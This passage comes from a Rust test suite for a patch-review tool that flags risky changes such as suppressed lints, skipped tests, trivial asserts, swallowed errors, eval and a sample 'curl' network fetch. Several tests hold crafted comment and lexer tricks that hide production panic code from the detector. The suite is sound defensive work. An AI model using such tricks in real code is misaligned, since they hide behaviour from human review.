            signals(&added("x.ts", &["// @ts-ignore"])),
            [S::CheckSuppressed]
        );
        assert_eq!(
            signals(&added("x.go", &["x := y //nolint:errcheck"])),
            [S::CheckSuppressed]
        );
        assert_eq!(
            signals(&added("src/x.rs", &["#[allow(dead_code)]"])),
            [S::CheckSuppressed]
        );
        // since 0.11.0 (F2b) an expectation is a suppression, with a reason as without, as an
        // allowance with a reason is
        for line in [
            "#[expect(dead_code, reason = \"r\")]",
            "#[allow(dead_code, reason = \"r\")]",
        ] {
            assert_eq!(signals(&added("src/x.rs", &[line])), [S::CheckSuppressed]);
        }
    }

    /// A conditional allowance through a raw identifier (`r#allow`, `r#cfg_attr`) is the
    /// attribute it names (the views read a raw identifier as the identifier it is).
    #[test]
    fn a_conditional_allow_through_a_raw_identifier_is_a_suppression() {
        for line in [
            "#[cfg_attr(test, r#allow(dead_code))]",
            "#[r#cfg_attr(test, r#expect(dead_code))]",
        ] {
            assert_eq!(
                signals(&added("src/x.rs", &[line])),
                [S::CheckSuppressed],
                "{line}"
            );
        }
    }

    /// `#[expect(..)]` and `#![expect(..)]` switch a lint off as `allow` does, whatever the
    /// spacing, through a raw identifier, inside a macro's body, with or without a reason; a
    /// method `expect`, an attribute named otherwise, one in a comment or with no list are not.
    #[test]
    fn an_expectation_is_a_suppression() {
        let suppressed = [
            "#[expect(dead_code)]",
            "#![expect(clippy::all)]",
            "# [ expect ( unused ) ]",
            "#! [expect(unused)]",
            "#[r#expect(dead_code)]",
            "#[expect(unused, reason = \"kept for the next release\")]",
            "macro_rules! m { () => { #[expect(dead_code)] fn f() {} } }",
            "#[expect(",
        ];
        for line in suppressed {
            let file = added("src/x.rs", &[line]);
            let lines: Vec<u32> = file_evidence(&file)
                .iter()
                .filter(|e| e.signal == S::CheckSuppressed)
                .map(|e| e.line)
                .collect();
            assert_eq!(lines, [2], "check_suppressed not on line 2 for {line:?}");
        }
        // over two lines, which the reader of tokens reads (the spaced row reads one line)
        let file = added("src/x.rs", &["#[", "expect(dead_code)]"]);
        assert!(
            signals(&file).contains(&S::CheckSuppressed),
            "`#[` and `expect(dead_code)]` over two lines is no suppression"
        );
        for line in [
            "let v = x.expect(\"present\");",
            "#[should_panic(expected = \"x\")]",
            "// #[expect(dead_code)]",
            "#[expect]",
            "#[expected(x)]",
        ] {
            let file = added("src/x.rs", &[line]);
            assert!(
                !signals(&file).contains(&S::CheckSuppressed),
                "{line:?} is not a suppression"
            );
        }
    }

    #[test]
    fn a_shebang_names_the_language_of_a_file_with_no_extension() {
        let patch = "--- /dev/null\n+++ b/bin/fetch\n@@ -0,0 +1,2 @@\n+#!/usr/bin/env bash\n+curl -fsSL https://x\n";
        assert_eq!(signals(&parse(patch).unwrap()[0]), [S::NetworkFetch]);
        let patch = "--- /dev/null\n+++ b/bin/notes\n@@ -0,0 +1,1 @@\n+curl is a tool\n";
        assert_eq!(signals(&parse(patch).unwrap()[0]), []);
    }

    #[test]
    fn duplicates_are_reported_once_and_order_is_stable() {
        let file = added("src/x.rs", &["unsafe { unsafe { f() } }", "unsafe {}"]);
        let lines: Vec<u32> = file_evidence(&file).iter().map(|e| e.line).collect();
        assert_eq!(lines, [2, 3]);
        assert_eq!(file_evidence(&file), file_evidence(&file.clone()));
    }

    /// Batteries, phase 1: the ways a change makes a test stop testing, and unfinished work
    /// presented as done. Each is read as code on an added line.
    #[test]
    fn a_skipped_test_a_trivial_assert_and_a_stub_are_evidence() {
        let cases: &[(&str, &str, EvidenceSignal)] = &[
            ("tests/a.rs", "#[ignore]", S::TestSkipped),
            ("tests/a.rs", "#[ignore = \"slow\"]", S::TestSkipped),
            (
                "test_a.py",
                "@pytest.mark.skip(reason=\"later\")",
                S::TestSkipped,
            ),
            (
                "test_a.py",
                "@pytest.mark.skipif(sys.platform == \"win32\")",
                S::TestSkipped,
            ),
            ("test_a.py", "@pytest.mark.xfail", S::TestSkipped),
            ("test_a.py", "    pytest.skip(\"later\")", S::TestSkipped),
            (
                "test_a.py",
                "@unittest.skipUnless(HAVE, \"x\")",
                S::TestSkipped,
            ),
            (
                "test_a.py",
                "        self.skipTest(\"later\")",
                S::TestSkipped,
            ),
            ("a.test.ts", "it.skip(\"adds\", () => {});", S::TestSkipped),
            (
                "a.test.ts",
                "describe.skip(\"suite\", () => {});",
                S::TestSkipped,
            ),
            ("a.test.ts", "test.todo(\"adds\");", S::TestSkipped),
            ("a.test.ts", "xit(\"adds\", () => {});", S::TestSkipped),
            ("a_test.go", "\tt.Skip(\"later\")", S::TestSkipped),
            ("a_test.go", "\tt.SkipNow()", S::TestSkipped),
            ("tests/a.rs", "    assert!(true);", S::TrivialAssert),
            (
                "tests/a.rs",
                "    assert_eq!(true, true);",
                S::TrivialAssert,
            ),
            ("test_a.py", "    assert True", S::TrivialAssert),
            (
                "test_a.py",
                "        self.assertTrue(True)",
                S::TrivialAssert,
            ),
            ("a.test.ts", "  expect(true).toBe(true);", S::TrivialAssert),
            ("a.test.ts", "  assert.ok(true);", S::TrivialAssert),
            ("src/a.rs", "    todo!()", S::StubAdded),
            ("src/a.rs", "    unimplemented!(\"later\")", S::StubAdded),
            ("a.py", "    raise NotImplementedError", S::StubAdded),
            (
                "a.py",
                "    raise NotImplementedError(\"later\")",
                S::StubAdded,
            ),
        ];
        for (path, line, signal) in cases {
            assert_eq!(signals(&added(path, &[line])), [*signal], "{path}: {line}");
        }
    }

    /// The same words where they are not that code: no evidence.
    #[test]
    fn near_misses_of_the_integrity_tokens_are_not_evidence() {
        let cases: &[(&str, &str)] = &[
            (
                "tests/a.rs",
                "// #[ignore] was here; assert!(true) and todo!() too",
            ),
            ("tests/a.rs", "let s = \"#[ignore] assert!(true) todo!()\";"),
            ("tests/a.rs", "#[ignored_by_default]"),
            ("tests/a.rs", "    assert!(true_enough(x));"),
            ("tests/a.rs", "    debug_assert!(truer);"),
            ("src/a.rs", "    my_todo!(x)"),
            (
                "test_a.py",
                "# pytest.mark.skip, assert True, raise NotImplementedError",
            ),
            ("test_a.py", "x = \"pytest.skip(\""),
            ("test_a.py", "    assert True_value"),
            ("test_a.py", "    assert Trueish is None"),
            ("a.py", "    raise NotImplementedErrorSubclass()"),
            ("a.py", "    x.raise_NotImplementedError()"),
            ("a.test.ts", "exit(code);"),
            ("a.test.ts", "submit.skip(1);"),
            ("a.test.ts", "console.assert(true);"),
            ("a.test.ts", "// it.skip(\"x\")"),
            ("a_test.go", "\tctx.t.Skip(\"x\")"),
            ("a_test.go", "\tit.Skip(\"x\")"),
            // the tokens of another language are not this file's
            ("a.go", "\ttodo!()"),
            ("a.ts", "#[ignore]"),
        ];
        for (path, line) in cases {
            assert_eq!(signals(&added(path, &[line])), [], "{path}: {line}");
        }
    }

    /// S3.16: Python `assert True` cannot fail only where its statement ends. Release 0.9.0
    /// labelled the token whatever followed it: eleven assertions that fail on every run, five
    /// that depend on a variable and a continued line (the seventeen rows of the hardening
    /// review's FINDINGS 0.1). Each is not labelled; the statement ended by the end of the
    /// line, a message, a `;` or a comment is.
    #[test]
    fn a_python_assert_true_is_trivial_only_where_its_statement_ends() {
        let path = "tests/test_app.py";
        for rest in [
            " == False",
            " and False",
            " is False",
            " != True",
            " in []",
            " - 1",
            " * 0",
            " ^ True",
            " < 0",
            ".__ne__(True)",
            " not in [True]",
            " and ready",
            " if ready else False",
            " & ready",
            " == ready",
            " is ready",
        ] {
            let line = format!("    assert True{rest}");
            assert_eq!(signals(&added(path, &[&line])), [], "{line}");
        }
        let continued = added(path, &["    assert True \\", "        and ready"]);
        assert_eq!(signals(&continued), [], "a continued line");
        for line in [
            "    assert True",
            "    assert True, \"msg\"",
            "    assert True,'msg'",
            "    assert True  # why",
            "    assert True; x = 1",
            "    assert True ;",
            "    assert True\t",
            "    if ready: assert True",
        ] {
            assert_eq!(signals(&added(path, &[line])), [S::TrivialAssert], "{line}");
        }
        // A stated limit: this cannot fail either, and is not labelled.
        assert_eq!(signals(&added(path, &["    assert True or ready"])), []);
    }

    /// A file from hunk body lines written as in a patch (`+`, `-` or a space first), after one
    /// context line `x`.
    fn hunk_of(path: &str, body: &[&str]) -> ReviewFile {
        let old = 1 + body.iter().filter(|l| !l.starts_with('+')).count();
        let new = 1 + body.iter().filter(|l| !l.starts_with('-')).count();
        let mut text = format!("--- a/{path}\n+++ b/{path}\n@@ -1,{old} +1,{new} @@\n x\n");
        for line in body {
            text.push_str(line);
            text.push('\n');
        }
        parse(&text).unwrap().remove(0)
    }

    /// A hunk that is the beginning of a new file: `body` lines without their `+`.
    fn new_file(path: &str, body: &[&str]) -> ReviewFile {
        let mut text = format!(
            "diff --git a/{path} b/{path}\nnew file mode 100644\n--- /dev/null\n+++ b/{path}\n@@ -0,0 +1,{} @@\n",
            body.len()
        );
        for line in body {
            text.push('+');
            text.push_str(line);
            text.push('\n');
        }
        parse(&text).unwrap().remove(0)
    }

    /// One item as the tests name it: its signal, its basis and its line.
    type Item = (EvidenceSignal, Basis, u32);

    fn found(file: &ReviewFile) -> Vec<Item> {
        file_evidence(file)
            .iter()
            .map(|e| (e.signal, e.basis, e.line))
            .collect()
    }

    /// Batteries, slice 2: a handler and its empty body are read together, on the line that
    /// opens the handler, and say that they were (`hunk`).
    #[test]
    fn an_error_handler_with_nothing_in_it_is_evidence_read_across_two_lines() {
        let swallowed = [(S::ErrorSwallowed, Basis::Hunk, 2)];
        let cases: &[(&str, &[&str])] = &[
            ("a.py", &["+except ValueError:", "+    pass"]),
            (
                "a.py",
                &["+    except (KeyError, OSError) as e:", "+        ..."],
            ),
            ("a.py", &["+except Exception: pass"]),
            (
                "a.py",
                &["+except:  # nothing to do", "+    pass  # really"],
            ),
            ("a.ts", &["+} catch (e) {}"]),
            ("a.ts", &["+} catch { }"]),
            ("a.ts", &["+} catch (err) {", "+}"]),
            ("a.ts", &["+try { f(); } catch ({ message }) {", "+}"]),
            ("a.go", &["+\tif err != nil {", "+\t}"]),
            ("a.go", &["+\tif err != nil {}"]),
            ("a.go", &["+\tif err := f(); err != nil {", "+\t}"]),
            // the body is the next line of the new file: a removed line between is not it,
            // and an unchanged line is
            (
                "a.py",
                &["+except ValueError:", "-    handle()", "+    pass"],
            ),
            ("a.py", &["+except ValueError:", "     pass"]),
        ];
        for (path, body) in cases {
            assert_eq!(found(&hunk_of(path, body)), swallowed, "{path}: {body:?}");
        }
    }

    /// An arm or an assignment that drops the error on one line is found by its token.
    #[test]
    fn an_error_dropped_on_one_line_is_lexical_evidence() {
        for (path, line) in [
            ("src/a.rs", "        Err(_) => {}"),
            ("src/a.rs", "        Err(_) => (),"),
            ("a.go", "\t_ = err"),
        ] {
            assert_eq!(
                found(&added(path, &[line])),
                [(S::ErrorSwallowed, Basis::Lexical, 2)],
                "{path}: {line}"
            );
        }
    }

    /// A handler that does something, one whose body the hunk does not show, and the same
    /// words elsewhere: no evidence.
    #[test]
    fn a_handler_that_handles_or_whose_body_is_unseen_is_not_evidence() {
        let cases: &[(&str, &[&str])] = &[
            ("a.py", &["+except ValueError:", "+    log(e)"]),
            ("a.py", &["+except ValueError:"]),
            ("a.py", &["+except ValueError:", "-    pass"]),
            ("a.py", &["+except ValueError: return None"]),
            ("a.py", &["+exceptional = 1", "+pass"]),
            ("a.py", &["+# except ValueError: pass"]),
            ("a.py", &["+s = \"except ValueError: pass\""]),
            ("a.py", &["+else:", "+    pass"]),
            ("a.ts", &["+} catch (e) { log(e); }"]),
            ("a.ts", &["+} catch (e) {", "+  log(e);"]),
            ("a.ts", &["+} catch (e) {"]),
            // a promise handler that does something (an empty one is evidence since review V3
            // round 1; before, no `.catch(…)` was read at all)
            ("a.ts", &["+p.catch((e) => { log(e); });"]),
            ("a.ts", &["+const catcher = {};"]),
            ("a.ts", &["+// } catch (e) {}"]),
            ("a.go", &["+\tif err != nil {", "+\t\treturn err"]),
            ("a.go", &["+\tif err == nil {", "+\t}"]),
            ("a.go", &["+\tif err != nil && retry {", "+\t}"]),
            ("a.go", &["+\tfor err != nil {", "+\t}"]),
            ("a.go", &["+\t_ = errors.New(\"x\")"]),
            ("src/a.rs", &["+        Err(e) => {}"]),
            ("src/a.rs", &["+        Err(_) => { log(); }"]),
            // another language's form
            ("a.go", &["+except ValueError:", "+    pass"]),
            ("a.py", &["+} catch (e) {}"]),
        ];
        for (path, body) in cases {
            assert_eq!(found(&hunk_of(path, body)), [], "{path}: {body:?}");
        }
    }

    /// A removed empty handler is the repair, and reading neighbours changes nothing a token
    /// rule finds: the same line, the same signals, the first rung.
    #[test]
    fn the_neighbour_reading_rule_leaves_token_evidence_as_it_was() {
        assert_eq!(
            found(&hunk_of("a.py", &["-except ValueError:", "-    pass"])),
            []
        );
        let file = hunk_of(
            "a.py",
            &["+import subprocess", "+subprocess.run(x)", "+eval(y)"],
        );
        assert_eq!(
            found(&file),
            [
                (S::ProcessSpawn, Basis::Lexical, 3),
                (S::DynamicEval, Basis::Lexical, 4),
            ]
        );
        assert_eq!(
            (Basis::Lexical.label(), Basis::Hunk.label()),
            ("lexical", "hunk")
        );
        assert!(Basis::Hunk > Basis::Lexical);
    }

    /// The integrity signals of a Rust hunk are read from its tokens, whatever the spelling
    /// and the lines. (Until 2026-11-14 a parser confirmed each of these, and the item said
    /// `syntax_fragment`; that value is gone with the parser.)
    #[test]
    fn the_tokens_of_a_hunk_give_rust_constructs_whatever_their_spelling() {
        let cases: &[(&str, &[&str], EvidenceSignal)] = &[
            (
                "src/a.rs",
                &["+    let v = f().unwrap();"],
                S::PanicPathAdded,
            ),
            (
                "src/a.rs",
                &["+    let v = f()", "+        .expect(\"set\");"],
                S::PanicPathAdded,
            ),
            ("tests/a.rs", &["+    assert!( true );"], S::TrivialAssert),
            (
                "tests/a.rs",
                &["+    assert!(true, \"always\");"],
                S::TrivialAssert,
            ),
            (
                "tests/a.rs",
                &["+    assert_eq!(true , true);"],
                S::TrivialAssert,
            ),
            (
                "tests/a.rs",
                &["+#[cfg_attr(miri, ignore)]", "+fn slow() {}"],
                S::TestSkipped,
            ),
            (
                "tests/a.rs",
                &["+#[ignore]", "+fn slow() {}"],
                S::TestSkipped,
            ),
            ("src/a.rs", &["+    todo!( )"], S::StubAdded),
            // the hunk closes a block it did not open, and opens one it does not close
            (
                "src/a.rs",
                &[
                    "     y",
                    " }",
                    "+fn b() {",
                    "+    if c {",
                    "+        h().unwrap();",
                ],
                S::PanicPathAdded,
            ),
        ];
        for (path, body, signal) in cases {
            let items = found(&hunk_of(path, body));
            assert_eq!(items.len(), 1, "{path}: {body:?}: {items:?}");
            assert_eq!(
                (items[0].0, items[0].1),
                (*signal, Basis::Lexical),
                "{path}: {body:?}"
            );
        }
        // the same constructs with their tokens on several lines say `hunk`
        let over_lines: &[(&[&str], EvidenceSignal, u32)] = &[
            (
                &["+    let v = f()", "+        .", "+        unwrap();"],
                S::PanicPathAdded,
                3,
            ),
            (
                &["+    assert!(", "+        true", "+    );"],
                S::TrivialAssert,
                2,
            ),
            (
                &["+#[cfg_attr(", "+    miri,", "+    ignore", "+)]"],
                S::TestSkipped,
                2,
            ),
            (&["+#[", "+    ignore]"], S::TestSkipped, 2),
            (&["+    todo", "+    !()"], S::StubAdded, 2),
        ];
        for (body, signal, line) in over_lines {
            assert_eq!(
                found(&hunk_of("tests/a.rs", body)),
                [(*signal, Basis::Hunk, *line)],
                "{body:?}"
            );
        }
    }

    /// The decision of 2026-11-14 (D1): nothing removes evidence. A panic path under an exact
    /// `#[cfg(test)]`, first attribute of a top-level item of a file the patch creates whole,
    /// used to be withdrawn as proved test code. The second independent review compiled four
    /// files that met every condition and panicked in production code (IR2-H-1 to IR2-H-4).
    /// Now each such item stands, at the same score as anywhere, and says `test_likely`.
    /// Before, each of these three files gave no evidence.
    #[test]
    fn a_panic_path_under_cfg_test_in_a_new_file_stands_and_is_marked_test_likely() {
        let marks = |body: &[&str]| -> Vec<(EvidenceSignal, Basis, u32, bool)> {
            file_evidence(&new_file("src/a.rs", body))
                .iter()
                .map(|e| (e.signal, e.basis, e.line, e.test_likely))
                .collect()
        };
        assert_eq!(
            marks(&[
                "pub fn real() {}",
                "",
                "#[cfg(test)]",
                "mod checks {",
                "    use super::*;",
                "    #[test]",
                "    fn a() {",
                "        assert_eq!(parse(\"x\").unwrap(), 1);",
                "        f().expect(\"set\");",
                "    }",
                "}",
            ]),
            [
                (S::PanicPathAdded, Basis::Lexical, 8, true),
                (S::PanicPathAdded, Basis::Lexical, 9, true),
            ]
        );
        assert_eq!(
            marks(&["#[cfg(test)]", "fn helper() {", "    f().unwrap();", "}"]),
            [(S::PanicPathAdded, Basis::Lexical, 3, true)]
        );
        assert_eq!(
            marks(&[
                "/// For tests.",
                "#[cfg(test)]",
                "#[inline]",
                "impl Thing {",
                "    fn make() -> Self { f().expect(\"x\") }",
                "}",
            ]),
            [(S::PanicPathAdded, Basis::Lexical, 5, true)]
        );
        // the mark changes no score: the same file without the attribute scores the same
        let score = |body: &[&str]| crate::risk::score_file(&new_file("src/a.rs", body)).0;
        assert_eq!(
            score(&["#[cfg(test)]", "fn helper() {", "    f().unwrap();", "}"]),
            score(&["#[inline]", "fn helper() {", "    f().unwrap();", "}"])
        );
    }

    /// Review V3 round 4, VD3R4-H-1. A hunk of an existing file that says it starts at line 1
    /// is not the beginning of the file: the header is the patch writer's word, and `git apply
    /// --unidiff-zero` or `-C0` applies the hunk further down, under a comment opened above
    /// it. Before, this production panic path was withdrawn. Since 2026-11-14 nothing is
    /// withdrawn anywhere, and these stay as cases that must keep their item.
    #[test]
    fn a_hunk_that_only_says_it_starts_the_file_keeps_its_panic_path() {
        let forged = parse(
            "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1,4 +1,4 @@\n #[cfg(test)] // */\n fn production() {\n-    safe();\n+    load().unwrap();\n }\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&forged), [(S::PanicPathAdded, Basis::Lexical, 3)]);
        // every line added and line 1 claimed, but the file is not new
        let inserted = parse(
            "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -0,0 +1,4 @@\n+#[cfg(test)]\n+fn helper() {\n+    load().unwrap();\n+}\n",
        )
        .unwrap()
        .remove(0);
        assert_eq!(found(&inserted), [(S::PanicPathAdded, Basis::Lexical, 3)]);
        // a new file in two hunks: neither is the whole file
        let two = parse(
            "diff --git a/src/a.rs b/src/a.rs\nnew file mode 100644\n--- /dev/null\n+++ b/src/a.rs\n@@ -0,0 +1,4 @@\n+#[cfg(test)]\n+fn helper() {\n+    load().unwrap();\n+}\n@@ -0,0 +5,1 @@\n+fn more() {}\n",
        );
        if let Ok(mut files) = two {
            let file = files.remove(0);
            assert!(
                found(&file).iter().any(|item| item.0 == S::PanicPathAdded),
                "a new file in two hunks was believed"
            );
        }
    }

    /// The owner's decision of 2026-11-14, on the reviewer's suggestion: a panic path that the
    /// hunk shows under a test attribute is not withdrawn (no test attribute is proof) and is
    /// not scored differently (a hint must not weaken a judge); it is marked, so that a reader
    /// can tell it from the same call in code that shows no sign of being a test.
    #[test]
    fn a_panic_path_under_a_test_attribute_stands_and_is_marked_test_likely() {
        let marks = |file: &ReviewFile| -> Vec<(EvidenceSignal, u32, bool)> {
            file_evidence(file)
                .iter()
                .map(|e| (e.signal, e.line, e.test_likely))
                .collect()
        };
        // in a change to an existing file, with one call inside another macro's arguments
        let test = hunk_of(
            "src/a.rs",
            &[
                "+#[test]",
                "+fn a() {",
                "+    f().unwrap();",
                "+    assert_eq!(g().unwrap(), 1);",
                "+}",
            ],
        );
        assert_eq!(
            marks(&test),
            [(S::PanicPathAdded, 4, true), (S::PanicPathAdded, 5, true)]
        );
        for attribute in ["+#[tokio::test]", "+#[rstest]", "+#[cfg(test)]"] {
            let file = hunk_of(
                "src/a.rs",
                &[attribute, "+fn a() {", "+    f().unwrap();", "+}"],
            );
            assert_eq!(marks(&file), [(S::PanicPathAdded, 4, true)], "{attribute}");
        }
        // code that shows no sign of being a test, and the function after a test
        let plain = hunk_of(
            "src/a.rs",
            &[
                "+#[test]",
                "+fn a() {}",
                "+fn real() {",
                "+    f().unwrap();",
                "+}",
            ],
        );
        assert_eq!(marks(&plain), [(S::PanicPathAdded, 5, false)]);
        // Review V3 round 7, VD3R7-L-1: a production function on the same line as a test, and
        // one line that holds a call of each
        for (line, marked) in [
            (
                "+#[test] fn check() {} fn production() { b().unwrap(); }",
                false,
            ),
            (
                "+#[test] fn check() { a().unwrap(); } fn production() { b().unwrap(); }",
                false,
            ),
            ("+#[test] fn check() { a().unwrap(); }", true),
        ] {
            assert_eq!(
                marks(&hunk_of("src/a.rs", &[line])),
                [(S::PanicPathAdded, 2, marked)],
                "{line}"
            );
        }
        // A test inside another macro's body. The parser did not read there and the item had
        // no hint; the tokens of a macro's body are tokens like any other, and it has one.
        let in_macro = hunk_of(
            "src/a.rs",
            &[
                "+outer! {",
                "+    #[test]",
                "+    fn check() {",
                "+        f().unwrap();",
                "+    }",
                "+}",
            ],
        );
        assert_eq!(marks(&in_macro), [(S::PanicPathAdded, 5, true)]);
        // only a panic path carries the mark
        let other = hunk_of(
            "tests/a.rs",
            &["+#[test]", "+fn a() {", "+    todo!();", "+}"],
        );
        assert_eq!(marks(&other), [(S::StubAdded, 4, false)]);
        // A hunk with a line of 70 KB. The parser did not read such a hunk, so nothing was
        // known and nothing was marked; no size switches the token reader off.
        let long = format!("+    f().unwrap(); // {}", "a".repeat(70_000));
        let large = hunk_of("src/a.rs", &["+#[test]", "+fn a() {", long.as_str(), "+}"]);
        assert_eq!(marks(&large), [(S::PanicPathAdded, 4, true)]);
        // a hint weakens nothing: the score is the score of the same call anywhere
        let unmarked = hunk_of(
            "src/a.rs",
            &["+fn a() {", "+    f().unwrap();", "+}", "+// x", "+// y"],
        );
        assert_eq!(
            crate::risk::score_file(&test).0,
            crate::risk::score_file(&unmarked).0
        );
    }

    /// Review V3 round 5, VD3R5-H-1. One section creates a file whose `#[cfg(test)]` a line
    /// comment follows; a later section for the same path prepends `/*`. Git applies both, and
    /// the function is in the program. Before, the panic path was withdrawn; then a plan
    /// counted the sections that name a path. Since 2026-11-14 a created file is read like any
    /// hunk, and since the parser left there is no plan: alone or beside another section, in
    /// either order, the item stands.
    #[test]
    fn a_created_file_is_read_like_any_other_hunk() {
        let created = "diff --git a/src/d.rs b/src/d.rs\nnew file mode 100644\n--- /dev/null\n+++ b/src/d.rs\n@@ -0,0 +1,4 @@\n+#[cfg(test)] // */\n+fn production() {\n+    load().unwrap();\n+}\n";
        let prepended = "diff --git a/src/d.rs b/src/d.rs\n--- a/src/d.rs\n+++ b/src/d.rs\n@@ -1,1 +1,2 @@\n+/*\n #[cfg(test)] // */\n";
        let stands = [(S::PanicPathAdded, Basis::Lexical, 3)];
        let alone = parse(created).unwrap();
        assert_eq!(found(&alone[0]), stands);
        assert!(file_evidence(&alone[0])[0].test_likely);
        let mut both = parse(created).unwrap();
        both.extend(parse(prepended).unwrap());
        let mut reversed = parse(prepended).unwrap();
        reversed.extend(parse(created).unwrap());
        for files in [both, reversed] {
            let at = files
                .iter()
                .position(|file| {
                    file.path == "src/d.rs" && file.patch_twin.hunks[0].lines.len() == 4
                })
                .unwrap();
            assert_eq!(found(&files[at]), stands);
            let ranked = crate::rank(&files);
            let created = ranked
                .iter()
                .find(|file| file.evidence.len() == 1)
                .expect("the created file is ranked with its item");
            assert_eq!(created.evidence[0].signal, S::PanicPathAdded);
        }
    }

    /// Independent review, IR-H-1. The withdrawal went by line: a production function that
    /// shares a line with a proved test function lost its panic path whenever the parser named
    /// no construct for it (the function form, or a call inside a macro's arguments). Compiled
    /// and run, both functions panicked. Nothing is withdrawn now; what goes by the line is
    /// the hint, and a line has it only when every panic path on it stands inside an item
    /// that spells a test.
    #[test]
    fn a_production_call_on_the_line_of_a_test_stands_and_has_no_hint() {
        let marks = |body: &[&str]| -> Vec<(EvidenceSignal, u32, bool)> {
            file_evidence(&new_file("src/a6.rs", body))
                .iter()
                .map(|e| (e.signal, e.line, e.test_likely))
                .collect()
        };
        assert_eq!(
            marks(&[
                "#[cfg(test)]",
                "fn t() { a().unwrap(); } pub fn production() -> u32 { Result::unwrap(crate::b()) }",
                "pub fn production2() -> u32 { vec![crate::b().unwrap()][0] } #[cfg(test)] fn t2() { a().unwrap(); }",
            ]),
            [(S::PanicPathAdded, 2, false), (S::PanicPathAdded, 3, false)]
        );
        // the controls: the test function alone on its line has the hint, with the attribute
        // on the line above or on the same line, and a comment after it is not code. Each of
        // these was withdrawn before 2026-11-14.
        for (body, line) in [
            (&["#[cfg(test)]", "fn t() { a().unwrap(); }"][..], 2),
            (
                &["#[cfg(test)] fn t() { a().unwrap(); } // only in tests"][..],
                1,
            ),
            (
                &[
                    "#[cfg(test)]",
                    "mod t {",
                    "    fn f() { vec![b().unwrap()][0] }",
                    "}",
                ][..],
                3,
            ),
        ] {
            assert_eq!(marks(body), [(S::PanicPathAdded, line, true)], "{body:?}");
        }
        // and the hint goes the same way: a production call in a macro's arguments beside a test
        let hinted: Vec<bool> = file_evidence(&hunk_of(
            "src/a.rs",
            &["+#[test] fn check() { a().unwrap(); } pub fn p() -> u32 { vec![b().unwrap()][0] }"],
        ))
        .iter()
        .map(|item| item.test_likely)
        .collect();
        assert_eq!(hinted, [false]);
    }

    /// Independent review, IR-H-2 and IR-L-1, and the second independent review, IR2-H-1 to
    /// IR2-H-4. Each of these is a new file in which the grammar sees a top-level item under
    /// an exact `#[cfg(test)]`, with no error in the tree, and the compiler sees production
    /// code: a first line the grammar reads as a shebang, a statement at the top level, a
    /// `//*` inside a block comment (the grammar does not count the nested opener), a
    /// character whose low byte is `*` or `/` (the grammar's scanner cuts it to eight bits), a
    /// comment the lexer's code view ends too early, and a `cr"\"` that is a raw string only
    /// from edition 2021. Each was compiled and run to a panic, and each gave no evidence. The
    /// parser removes nothing now, so each reports its panic path.
    #[test]
    fn a_file_the_compiler_reads_otherwise_keeps_its_panic_path() {
        for (body, line) in [
            (
                &[
                    "#! /**/ [allow(unused)] /*",
                    "#[cfg(test)] // */",
                    "pub mod t {",
                    "    pub fn production() -> u32 { crate::b().unwrap() }",
                    "}",
                ][..],
                4,
            ),
            (
                &[
                    "---x",
                    ";#[cfg(test)] /*",
                    "---",
                    "// */",
                    "mod t {",
                    "    pub fn production() -> u32 { super::b().unwrap() }",
                    "}",
                ][..],
                6,
            ),
            // IR2-H-1
            (
                &[
                    "/* //* */ #[cfg(test)] // */",
                    "pub mod t {",
                    "    pub fn production() -> u32 { crate::b().unwrap() }",
                    "}",
                ][..],
                3,
            ),
            // IR2-H-2, both ways
            (
                &[
                    "macro_rules! live { (#[cfg(test)] $($rest:tt)*) => { $($rest)* }; }",
                    "/* įĪ */ live! { // */",
                    "#[cfg(test)]",
                    "pub mod t {",
                    "    pub fn production() -> u32 { crate::b().unwrap() }",
                    "}",
                    "/* įĪ */ } // */",
                ][..],
                5,
            ),
            (
                &[
                    "/* /* Īį */ #[cfg(test)] // */",
                    "pub mod t {",
                    "    pub fn production() -> u32 { crate::b().unwrap() }",
                    "}",
                ][..],
                3,
            ),
            // IR2-H-3, with a method call and with the function form
            (
                &[
                    "#[cfg(test)]",
                    "fn t() { a().unwrap(); /* /* */ \" */ } pub fn production() -> u32 { crate::b().unwrap() }",
                    "/* /* */ } */",
                ][..],
                2,
            ),
            (
                &[
                    "#[cfg(test)]",
                    "fn t() { a().unwrap(); /* /* */ // */ } pub fn production() -> u32 { Result::unwrap(crate::b()) }",
                    "/* /* */ } */",
                ][..],
                2,
            ),
            // IR2-H-4
            (
                &[
                    "macro_rules! live { ($a:ident $b:literal $($rest:tt)*) => { $($rest)* }; }",
                    "live! { cr\"\\\" }",
                    "#[cfg(test)] pub mod t { // \"",
                    "    pub fn production() -> u32 { crate::b().unwrap() }",
                    "}",
                ][..],
                4,
            ),
        ] {
            let items = found(&new_file("src/s.rs", body));
            assert!(
                items
                    .iter()
                    .any(|item| (item.0, item.2) == (S::PanicPathAdded, line)),
                "{body:?}: {items:?}"
            );
        }
    }

    /// Second independent review, IR2-L-1 and IR2-M-2, closed 2026-11-14 (review round 12).
    /// The compiler nests block comments, and the code view now does: it reads Rust as the
    /// compiler's lexer reads it. After `/* /* */ " */` and after `/* /* */ // */` the rest of
    /// the line is code, so the production function there is seen: the line holds a panic
    /// path outside the test function too and loses its hint, as it did while a parser read
    /// the hunk. Until then the view ended the comment at the first `*/` and took the rest of
    /// the line for a string or a comment: the hint was wrong on these two lines, and a call
    /// that stood alone after such a comment left nothing (it was declared).
    #[test]
    fn after_a_nested_comment_the_hint_is_the_code_views() {
        let hints = |body: &[&str]| -> Vec<(u32, bool)> {
            file_evidence(&new_file("src/n1.rs", body))
                .iter()
                .filter(|e| e.signal == S::PanicPathAdded)
                .map(|e| (e.line, e.test_likely))
                .collect()
        };
        // (as while the parser read; `true`, both, while the view did not nest the comment)
        assert_eq!(
            hints(&[
                "#[cfg(test)]",
                "fn t() { a().unwrap(); /* /* */ \" */ } pub fn production() -> u32 { crate::b().unwrap() }",
            ]),
            [(2, false)]
        );
        assert_eq!(
            hints(&[
                "#[cfg(test)]",
                "fn t() { a().unwrap(); /* /* */ // */ } pub fn production() -> u32 { Result::unwrap(crate::b()) }",
            ]),
            [(2, false)]
        );
        // the control: the test function alone, with the same comment, has the hint
        assert_eq!(
            hints(&["#[cfg(test)]", "fn t() { a().unwrap(); /* /* */ \" */ }",]),
            [(2, true)]
        );
        // With no other call on the line, what stands after such a comment is found (the
        // parser named these three; they left nothing while the view did not nest: second
        // independent review, IR2-M-2).
        for (line, signal) in [
            (
                "+    /* /* */ // */ let v = Result::unwrap(x);",
                S::PanicPathAdded,
            ),
            ("+    /* /* */ // */ let v = x.unwrap();", S::PanicPathAdded),
